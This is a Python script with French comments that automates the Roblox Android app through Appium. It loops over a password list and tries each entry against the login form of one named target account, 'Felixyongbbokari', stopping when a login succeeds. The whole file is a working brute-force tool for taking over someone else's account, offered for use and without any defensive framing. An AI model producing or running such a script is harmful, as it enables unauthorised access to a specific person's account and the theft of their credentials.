from appium import webdriver
from appium.options.android import UiAutomator2Options
import time

# Configuration des capacités
desired_caps = {
    'platformName': 'Android',  # Ou 'iOS' si tu utilises un appareil iOS
    'platformVersion': '10',    # Remplace par la version de ton appareil
    'deviceName': 'MyDevice',   # Remplace par le nom de ton appareil
    'appPackage': 'com.roblox.client',  # Remplace par le package de l'application Roblox
    'appActivity': 'com.roblox.client.MainActivity',  # Remplace par l'activité principale de l'application Roblox
}

# Créer une instance des options
options = UiAutomator2Options()
options.set_capabilities(desired_caps)

# Connexion à Appium
driver = webdriver.Remote('http://localhost:4723/wd/hub', options=options)

# Attendre que l'application se charge
time.sleep(5)

# Trouver les éléments de l'interface utilisateur
username_field = driver.find_element_by_id('com.roblox.client:id/username_field')  # Remplace par l'ID réel
password_field = driver.find_element_by_id('com.roblox.client:id/password_field')  # Remplace par l'ID réel
login_button = driver.find_element_by_id('com.roblox.client:id/login_button')      # Remplace par l'ID réel

# Nom d'utilisateur cible
target_username = 'Felixyongbbokari'

# Lire les mots de passe depuis le fichier
with open('passwords.txt', 'r') as file:
    passwords = file.readlines()

# Boucle à travers chaque mot de passe
for password in passwords:
    password = password.strip()
    print(f"Trying password: {password}")

    # Entrer le nom d'utilisateur et le mot de passe
    username_field.send_keys(target_username)
    password_field.send_keys(password)

    # Cliquer sur le bouton de connexion
    login_button.click()

    # Attendre quelques secondes pour voir le résultat
    time.sleep(3)

    # Vérifier si la connexion a réussi
    if 'errorMessage' not in driver.page_source:
        print(f"Success! Password is: {password}")
        break  # Sortir de la boucle dès que le mot de passe correct est trouvé
    else:
        print(f"Failed with password: {password}")

        # Réinitialiser les champs pour le prochain essai
        username_field.clear()
        password_field.clear()

# Fermer l'application
driver.quit()
